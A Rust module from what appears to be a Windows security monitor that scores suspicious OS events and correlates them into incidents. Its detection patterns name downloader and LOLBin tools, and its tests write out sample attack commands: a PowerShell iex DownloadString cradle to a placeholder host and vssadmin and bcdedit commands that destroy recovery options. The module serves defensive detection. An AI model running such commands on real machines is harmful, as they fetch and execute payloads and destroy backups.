//! Deterministic OS security scoring and bounded incident correlation.
//!
//! A signature, encoded argument or first observation alone never proves an attack.
//! No policy change, process termination or automatic allow-listing occurs here.

use sha2::{Digest, Sha256};
use std::collections::BTreeMap;

use r13_model::{
    AppIdentity, RiskLevel, RiskReason, RiskSummary, SecurityEvent, SecurityEventKind as K, SecurityFlag as F,
};

/// Maximum incident and actor contexts retained in memory.
pub const MAX_SECURITY_INCIDENTS: usize = 2048;
/// Related actions within ten minutes update an existing incident.
pub const SECURITY_INCIDENT_MS: i64 = 600_000;

/// Security findings use evidence-dependent scores rather than fixed weights.
pub const SECURITY_FINDINGS: &[(&str, &str)] = &[
    ("security.protection_changed", "Windows protection configuration changed."),
    ("security.protection_weakened", "A protection was disabled or a broad exclusion was added."),
    ("security.persistence", "A startup entry, service, task or WMI subscription changed."),
    ("security.admin_access", "Membership of a privileged local group changed."),
    ("security.remote_access", "A remote logon was observed, with any available account context."),
    ("security.log_cleared", "An event log was cleared."),
    ("security.vulnerable_driver", "A loaded driver matched an exact whole-image Authenticode SHA-256 indicator."),
    ("security.driver", "A loaded driver was observed."),
    ("security.credential_access", "A process held or requested dangerous access to LSASS."),
    ("security.execution_chain", "A selected script or administration process had suspicious execution features."),
    ("security.recovery_tampering", "A recovery-disabling or backup-deletion command was requested."),
    ("security.file_burst", "File metadata changes formed an unusual burst."),
    ("security.canary", "A monitored canary changed."),
    ("security.process_tampering", "The system monitor reported process tampering."),
];

/// Metadata enrichment and final risk for a stored security action.
#[derive(Clone, Debug)]
pub struct SecurityAssessment {
    /// Explainable attention, never a malware probability.
    pub risk: RiskSummary,
    /// A first suspicious action or an escalation, rather than a duplicate.
    pub notify: bool,
}

#[derive(Clone, Debug)]
struct Incident {
    id: u64,
    first: i64,
    last: i64,
    count: u32,
    level: RiskLevel,
}

/// Bounded metadata retained for correlation; recreated for each service generation.
#[derive(Clone, Debug, Default)]
pub struct SecurityBook {
    incidents: BTreeMap<String, Incident>,
    recovery: BTreeMap<String, i64>,
    execution: BTreeMap<String, i64>,
    privileged: BTreeMap<String, i64>,
    next_id: u64,
}

fn key(event: &SecurityEvent, app: Option<&AppIdentity>) -> String {
    if event.family == r13_model::SecurityFamily::Access
        && let Some(sid) = &event.target_user_sid
    {
        return format!("{:x}", Sha256::digest(format!("sid:{sid}")));
    }
    let actor = app
        .map(|a| a.path.to_lowercase())
        .or_else(|| event.related_image.as_ref().map(|s| s.to_lowercase()))
        .or_else(|| event.process.map(|p| format!("{}:{}", p.pid, p.created)))
        .unwrap_or_else(|| event.object.to_lowercase());
    // Hash the complete normalized identity: a shared long directory prefix
    // must never silence a different executable's first suspicious finding.
    format!("{:x}", Sha256::digest(actor.as_bytes()))
}

fn recent(map: &BTreeMap<String, i64>, actor: &str, now: i64) -> bool {
    map.get(actor).is_some_and(|at| (0..=SECURITY_INCIDENT_MS).contains(&now.saturating_sub(*at)))
}

fn bounded_insert(map: &mut BTreeMap<String, i64>, actor: String, at: i64) {
    if !map.contains_key(&actor)
        && map.len() >= MAX_SECURITY_INCIDENTS
        && let Some(old) = map.iter().min_by_key(|(_, at)| **at).map(|(key, _)| key.clone())
    {
        map.remove(&old);
    }
    map.insert(actor, at);
}

fn basename(image: &str) -> String {
    image.rsplit(['\\', '/']).next().unwrap_or(image).to_ascii_lowercase()
}

/// Whether new instances of this script/administration tool merit bounded argument inspection.
pub fn selected_launch(image: &str) -> bool {
    matches!(
        basename(image).as_str(),
        "powershell.exe"
            | "pwsh.exe"
            | "cmd.exe"
            | "mshta.exe"
            | "wscript.exe"
            | "cscript.exe"
            | "rundll32.exe"
            | "regsvr32.exe"
            | "certutil.exe"
            | "bitsadmin.exe"
            | "curl.exe"
            | "wget.exe"
            | "python.exe"
            | "pythonw.exe"
            | "node.exe"
            | "vssadmin.exe"
            | "wbadmin.exe"
            | "bcdedit.exe"
            | "wmic.exe"
            | "diskshadow.exe"
    )
}

fn argument_tokens(text: &str) -> Vec<&str> {
    text.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')' | '{' | '}' | ';' | '|' | ','))
        .filter(|t| !t.is_empty())
        .take(1024)
        .collect()
}

/// Classify arguments transiently. Returned metadata never contains the command line,
/// downloaded URL, encoded payload or file contents.
pub fn classify_launch(image: &str, parent_image: Option<&str>, command_line: Option<&str>) -> SecurityEvent {
    let mut e = SecurityEvent::new(K::ProcessLaunch, image, r13_model::SecurityOrigin::ProcessTelemetry);
    e.related_image = Some(image.to_string());
    let name = basename(image);
    let parent = parent_image.map(basename).unwrap_or_default();
    if matches!(
        name.as_str(),
        "powershell.exe"
            | "pwsh.exe"
            | "cmd.exe"
            | "mshta.exe"
            | "wscript.exe"
            | "cscript.exe"
            | "rundll32.exe"
            | "regsvr32.exe"
            | "python.exe"
            | "pythonw.exe"
            | "node.exe"
    ) {
        e.flags.push(F::ScriptHost);
    }
    if matches!(
        parent.as_str(),
        "chrome.exe"
            | "msedge.exe"
            | "firefox.exe"
            | "brave.exe"
            | "opera.exe"
            | "vivaldi.exe"
            | "yandex.exe"
            | "browser.exe"
    ) {
        e.flags.push(F::BrowserParent);
    }
    if matches!(
        parent.as_str(),
        "winword.exe"
            | "excel.exe"
            | "powerpnt.exe"
            | "outlook.exe"
            | "acrord32.exe"
            | "acrobat.exe"
            | "foxitreader.exe"
            | "thunderbird.exe"
            | "sumatrapdf.exe"
    ) {
        e.flags.push(F::DocumentParent);
    }
    let Some(command) = command_line.filter(|s| s.len() <= 32 * 1024) else { return e };
    // Borrow the short-lived scrubbed input instead of making a second copy
    // of potentially sensitive arguments in an ordinary heap allocation.
    let tokens = argument_tokens(command);
    let has = |word: &str| tokens.iter().any(|token| token.eq_ignore_ascii_case(word));
    let contains =
        |word: &str| command.as_bytes().windows(word.len()).any(|part| part.eq_ignore_ascii_case(word.as_bytes()));
    let delete = has("delete") || has("/delete");
    let recovery = match name.as_str() {
        "vssadmin.exe" => delete && has("shadows"),
        "wmic.exe" => has("shadowcopy") && has("delete"),
        "wbadmin.exe" => delete && (has("catalog") || has("systemstatebackup") || has("backup")),
        "bcdedit.exe" => (has("recoveryenabled") && has("no")) || (has("bootstatuspolicy") && has("ignoreallfailures")),
        _ => false,
    };
    if recovery {
        e.kind = K::RecoveryChanged;
        e.family = e.kind.family();
        e.flags.push(F::Requested);
        e.object = format!("recovery:{name}");
        e.flags.push(if name == "bcdedit.exe" { F::Disabled } else { F::Delete });
        if has("/all") || name == "bcdedit.exe" || name == "wbadmin.exe" {
            e.flags.push(F::BroadScope);
        }
        return e;
    }
    if ["-encodedcommand", "-enc", "-ec", "/encodedcommand"].iter().any(|word| has(word)) {
        e.flags.push(F::Encoded);
    }
    let url = contains("http://") || contains("https://");
    let downloader = ["downloadstring", "downloadfile", "invoke-webrequest", "invoke-restmethod", "start-bitstransfer"]
        .iter()
        .any(|s| contains(s))
        || (url && (has("iwr") || has("irm") || matches!(name.as_str(), "curl.exe" | "wget.exe" | "bitsadmin.exe")))
        || (name == "certutil.exe" && url && has("-urlcache"));
    let executor = has("iex")
        || contains("invoke-expression")
        || contains("start-process")
        || (contains("&&")
            && tokens.iter().any(|s| {
                s.as_bytes()
                    .get(s.len().saturating_sub(4)..)
                    .is_some_and(|tail| tail.eq_ignore_ascii_case(b".exe") || tail.eq_ignore_ascii_case(b".ps1"))
            }));
    if downloader {
        e.flags.push(F::DownloadsPayload);
    }
    if executor {
        e.flags.push(F::ExecutesPayload);
    }
    if (name == "mshta.exe" && url) || (name == "regsvr32.exe" && url && contains("scrobj.dll")) {
        e.flags.extend([F::DownloadsPayload, F::ExecutesPayload]);
    }
    e.bound();
    e
}

/// Score a single action with explicit optional correlation facts.
pub fn assess_security(
    event: &SecurityEvent,
    app: Option<&AppIdentity>,
    recovery_recent: bool,
    execution_recent: bool,
) -> RiskSummary {
    let h = |f| event.has(f);
    let risky_target = h(F::UserWritable) && (h(F::RecentFile) || h(F::Unsigned) || h(F::Untrusted));
    let identity_risky = app.is_some_and(|a| {
        matches!(a.signature, r13_model::SignatureState::Unsigned | r13_model::SignatureState::Untrusted)
            && matches!(a.path_class, r13_model::PathClass::Temp | r13_model::PathClass::UserProfile)
    });
    let (code, mut score): (&str, i16) = match event.kind {
        K::ProtectionChanged if h(F::Denied) => ("security.protection_changed", 20),
        K::ProtectionChanged if h(F::Disabled) || (h(F::Added) && h(F::BroadScope)) => {
            ("security.protection_weakened", 65)
        }
        K::ProtectionChanged => ("security.protection_changed", 0),
        K::PersistenceChanged if h(F::Removed) => ("security.persistence", 0),
        K::PersistenceChanged => (
            "security.persistence",
            if risky_target && (h(F::SystemAccount) || h(F::Elevated) || execution_recent) {
                70
            } else if risky_target || h(F::ScriptHost) {
                35
            } else {
                10
            },
        ),
        K::AdminGroupChanged => (
            "security.admin_access",
            if h(F::Removed) {
                10
            } else if h(F::NewAccount) || h(F::UserWritable) || execution_recent {
                70
            } else {
                40
            },
        ),
        K::RemoteLogon => (
            "security.remote_access",
            if h(F::NewAccount) || h(F::FailedLogons) || h(F::PrivilegeGranted) { 65 } else { 10 },
        ),
        K::LogCleared => ("security.log_cleared", 65),
        K::DriverLoaded if h(F::KnownVulnerable) => ("security.vulnerable_driver", 90),
        K::DriverLoaded => ("security.driver", if risky_target { 50 } else { 10 }),
        K::ProcessAccess if h(F::LsassTarget) && h(F::DangerousAccess) => {
            ("security.credential_access", if identity_risky || risky_target || h(F::Untrusted) { 80 } else { 45 })
        }
        K::ProcessAccess => ("security.credential_access", 0),
        K::ProcessLaunch => {
            let chain = h(F::ScriptHost) && (h(F::BrowserParent) || h(F::DocumentParent));
            let payload = h(F::DownloadsPayload) && h(F::ExecutesPayload);
            (
                "security.execution_chain",
                if (chain && payload) || (payload && (risky_target || h(F::Encoded))) {
                    75
                } else if payload || (chain && h(F::Encoded)) {
                    40
                } else {
                    0
                },
            )
        }
        K::RecoveryChanged => ("security.recovery_tampering", if h(F::Delete) || h(F::Disabled) { 65 } else { 10 }),
        K::FileMutation => (
            "security.file_burst",
            if h(F::HighVolume) && h(F::MultipleDirectories) && (h(F::ExtensionChanged) || h(F::Delete)) {
                if recovery_recent { 90 } else { 40 }
            } else {
                0
            },
        ),
        K::CanaryChanged => ("security.canary", if h(F::Baseline) { 0 } else { 60 }),
        K::ProcessTampering => ("security.process_tampering", 80),
    };
    if h(F::Baseline) {
        score = 0;
    }
    // A bounded explicit maintenance decision can lower attention. A signature
    // by itself never grants this exemption.
    if h(F::ApprovedContext) && !h(F::KnownVulnerable) {
        score = score.min(20);
    }
    let score = score.clamp(0, 100) as u8;
    RiskSummary {
        score,
        level: if score >= 60 {
            RiskLevel::Suspicious
        } else if score >= 30 {
            RiskLevel::Attention
        } else {
            RiskLevel::Info
        },
        reasons: vec![RiskReason { code: code.into(), weight: i16::from(score) }],
        alternatives: Vec::new(),
    }
}

impl SecurityBook {
    /// Empty bounded correlation state.
    pub fn new() -> Self {
        Self::default()
    }

    /// Assign an incident and score, retaining related metadata for ten minutes.
    pub fn observe(&mut self, event: &mut SecurityEvent, app: Option<&AppIdentity>, now: i64) -> SecurityAssessment {
        event.bound();
        let actor = key(event, app);
        self.recovery.retain(|_, at| (0..=SECURITY_INCIDENT_MS).contains(&now.saturating_sub(*at)));
        self.execution.retain(|_, at| (0..=SECURITY_INCIDENT_MS).contains(&now.saturating_sub(*at)));
        self.privileged.retain(|_, at| (0..=SECURITY_INCIDENT_MS).contains(&now.saturating_sub(*at)));
        if event.kind == K::AdminGroupChanged
            && let Some(sid) = &event.target_user_sid
        {
            if event.has(F::Removed) {
                self.privileged.remove(sid);
            } else if event.has(F::Added) && !event.has(F::Baseline) {
                bounded_insert(&mut self.privileged, sid.clone(), now);
            }
        }
        if event.kind == K::RemoteLogon
            && event.target_user_sid.as_ref().is_some_and(|sid| recent(&self.privileged, sid, now))
            && !event.has(F::PrivilegeGranted)
        {
            event.flags.push(F::PrivilegeGranted);
        }
        let recovery_recent = recent(&self.recovery, &actor, now)
            || (event.process.is_none()
                && self.recovery.values().any(|at| (0..=120_000).contains(&now.saturating_sub(*at))));
        let execution_recent = recent(&self.execution, &actor, now);
        let risk = assess_security(event, app, recovery_recent, execution_recent);
        if event.kind == K::RecoveryChanged && risk.level >= RiskLevel::Suspicious {
            bounded_insert(&mut self.recovery, actor.clone(), now);
        }
        if event.kind == K::ProcessLaunch && risk.level >= RiskLevel::Attention {
            bounded_insert(&mut self.execution, actor.clone(), now);
        }
        // A clock rollback starts fresh context; it never makes old evidence recent.
        self.incidents.retain(|_, i| now >= i.last && now.saturating_sub(i.last) <= SECURITY_INCIDENT_MS);
        let incident_key = format!("{:?}:{}", event.family, actor);
        if !self.incidents.contains_key(&incident_key)
            && self.incidents.len() >= MAX_SECURITY_INCIDENTS
            && let Some(old) = self.incidents.iter().min_by_key(|(_, i)| i.last).map(|(k, _)| k.clone())
        {
            self.incidents.remove(&old);
        }
        let mut is_new = false;
        let incident = self.incidents.entry(incident_key).or_insert_with(|| {
            self.next_id = self.next_id.saturating_add(1);
            is_new = true;
            Incident { id: self.next_id, first: now, last: now, count: 0, level: RiskLevel::Info }
        });
        let escalated = !is_new && risk.level > incident.level;
        incident.count = incident.count.saturating_add(event.count.max(1));
        incident.last = now;
        incident.level = incident.level.max(risk.level);
        event.incident_id = Some(format!("{}-{}", incident.first, incident.id));
        event.incident_count = incident.count;
        event.incident_escalated = escalated;
        SecurityAssessment { notify: risk.level >= RiskLevel::Suspicious && (is_new || escalated), risk }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use r13_model::SecurityOrigin;

    fn event(kind: K, flags: &[F]) -> SecurityEvent {
        let mut e = SecurityEvent::new(kind, "test", SecurityOrigin::EventLog);
        e.flags = flags.to_vec();
        e
    }

    #[test]
    fn ordinary_single_signals_and_initial_state_do_not_alert() {
        for e in [
            event(K::ProcessLaunch, &[F::ScriptHost, F::Encoded]),
            event(K::DriverLoaded, &[F::Unsigned]),
            event(K::PersistenceChanged, &[F::Added]),
            event(K::RemoteLogon, &[F::ExternalAddress]),
            event(K::ProtectionChanged, &[F::Disabled, F::Baseline]),
        ] {
            assert_eq!(assess_security(&e, None, false, false).level, RiskLevel::Info);
        }
    }

    #[test]
    fn privileged_remote_correlation_uses_exact_target_sid_and_respects_removal_and_expiry() {
        let mut book = SecurityBook::new();
        let mut membership = event(K::AdminGroupChanged, &[F::Added]);
        membership.target_user_sid = Some("S-1-5-21-1000".into());
        book.observe(&mut membership, None, 1_000);
        let remote = |sid: &str| {
            let mut e = event(K::RemoteLogon, &[]);
            e.target_user_sid = Some(sid.into());
            e
        };
        let mut other = remote("S-1-5-21-1001");
        assert_eq!(book.observe(&mut other, None, 2_000).risk.level, RiskLevel::Info);
        let mut matched = remote("S-1-5-21-1000");
        assert_eq!(book.observe(&mut matched, None, 2_000).risk.level, RiskLevel::Suspicious);
        assert!(matched.has(F::PrivilegeGranted));
        let mut expired = remote("S-1-5-21-1000");
        assert_eq!(book.observe(&mut expired, None, SECURITY_INCIDENT_MS + 1_001).risk.level, RiskLevel::Info);
        book.observe(&mut membership, None, SECURITY_INCIDENT_MS + 2_000);
        membership.flags = vec![F::Removed];
        book.observe(&mut membership, None, SECURITY_INCIDENT_MS + 3_000);
        let mut removed = remote("S-1-5-21-1000");
        assert_eq!(book.observe(&mut removed, None, SECURITY_INCIDENT_MS + 4_000).risk.level, RiskLevel::Info);
    }

    #[test]
    fn long_paths_with_a_shared_prefix_keep_independent_notifications() {
        let mut book = SecurityBook::new();
        let prefix = format!(r"C:\Users\Example\{}\", "long-directory\\".repeat(60));
        let mut first = event(K::ProcessTampering, &[]);
        first.related_image = Some(format!("{prefix}first.exe"));
        let mut second = event(K::ProcessTampering, &[]);
        second.related_image = Some(format!("{prefix}second.exe"));
        assert!(book.observe(&mut first, None, 1_000).notify);
        assert!(book.observe(&mut second, None, 1_001).notify);
        assert_ne!(first.incident_id, second.incident_id);
        assert!(!book.observe(&mut first, None, 1_002).notify);
    }

    #[test]
    fn strong_combinations_and_authoritative_detections_alert() {
        for e in [
            event(K::ProcessLaunch, &[F::ScriptHost, F::DocumentParent, F::DownloadsPayload, F::ExecutesPayload]),
            event(K::PersistenceChanged, &[F::Added, F::UserWritable, F::RecentFile, F::SystemAccount]),
            event(K::DriverLoaded, &[F::KnownVulnerable]),
            event(K::ProtectionChanged, &[F::Disabled]),
            event(K::ProcessTampering, &[]),
            event(K::LogCleared, &[]),
        ] {
            assert_eq!(assess_security(&e, None, false, false).level, RiskLevel::Suspicious, "{e:?}");
        }
    }

    #[test]
    fn file_burst_needs_recovery_context_for_suspicion() {
        let e = event(K::FileMutation, &[F::HighVolume, F::MultipleDirectories, F::ExtensionChanged]);
        assert_eq!(assess_security(&e, None, false, false).level, RiskLevel::Attention);
        assert_eq!(assess_security(&e, None, true, false).level, RiskLevel::Suspicious);
    }

    #[test]
    fn incidents_update_and_escalate_without_repeated_notifications() {
        let mut book = SecurityBook::new();
        let mut e = event(K::PersistenceChanged, &[F::Added]);
        assert!(!book.observe(&mut e, None, 0).notify);
        let id = e.incident_id.clone();
        e.flags.extend([F::UserWritable, F::RecentFile, F::SystemAccount]);
        assert!(book.observe(&mut e, None, 1).notify);
        assert!(e.incident_escalated);
        assert_eq!(e.incident_id, id);
        assert!(!book.observe(&mut e, None, 2).notify);
        assert_eq!(e.incident_count, 3);
        assert!(book.observe(&mut e, None, SECURITY_INCIDENT_MS + 3).notify);
    }

    #[test]
    fn rollback_expires_context_and_memory_is_bounded() {
        let mut book = SecurityBook::new();
        let mut e = event(K::RecoveryChanged, &[F::Delete]);
        book.observe(&mut e, None, 100);
        let id = e.incident_id.clone();
        book.observe(&mut e, None, 99);
        assert_ne!(id, e.incident_id);
        for n in 0..MAX_SECURITY_INCIDENTS + 5 {
            e.object = n.to_string();
            book.observe(&mut e, None, 100);
        }
        assert_eq!(book.incidents.len(), MAX_SECURITY_INCIDENTS);
        assert!(book.recovery.len() <= MAX_SECURITY_INCIDENTS);
    }

    #[test]
    fn launch_classification_uses_actions_not_just_tool_or_encoding() {
        let normal = classify_launch(
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            Some("explorer.exe"),
            Some("powershell -EncodedCommand TEST"),
        );
        assert_eq!(assess_security(&normal, None, false, false).score, 0);
        let chain = classify_launch(
            "powershell.exe",
            Some("WINWORD.EXE"),
            Some("powershell -c iex (New-Object Net.WebClient).DownloadString('https://example.invalid/a')"),
        );
        assert_eq!(assess_security(&chain, None, false, false).level, RiskLevel::Suspicious);
        assert!(!serde_json::to_string(&chain).unwrap().contains("example.invalid"));
        assert_eq!(classify_launch("vssadmin.exe", None, Some("vssadmin list shadows")).kind, K::ProcessLaunch);
        assert_eq!(
            classify_launch("vssadmin.exe", None, Some("vssadmin delete shadows /all /quiet")).kind,
            K::RecoveryChanged
        );
        assert_eq!(classify_launch("cmd.exe", None, Some("echo vssadmin delete shadows")).kind, K::ProcessLaunch);
        assert_eq!(
            classify_launch("bcdedit.exe", None, Some("bcdedit /set {default} recoveryenabled No")).kind,
            K::RecoveryChanged
        );
    }

    #[test]
    fn borrowed_argument_classification_preserves_case_insensitive_matching() {
        let lower = classify_launch(
            "powershell.exe",
            Some("winword.exe"),
            Some("powershell -enc secret; iwr https://example.invalid/秘密 && payload.exe"),
        );
        let upper = classify_launch(
            "powershell.exe",
            Some("WINWORD.EXE"),
            Some("POWERSHELL -ENC SECRET; IWR HTTPS://EXAMPLE.INVALID/秘密 && PAYLOAD.EXE"),
        );
        assert_eq!(lower.flags, upper.flags);
        assert_eq!(assess_security(&upper, None, false, false).level, RiskLevel::Suspicious);
        assert!(!serde_json::to_string(&upper).unwrap().contains("SECRET"));
    }
}
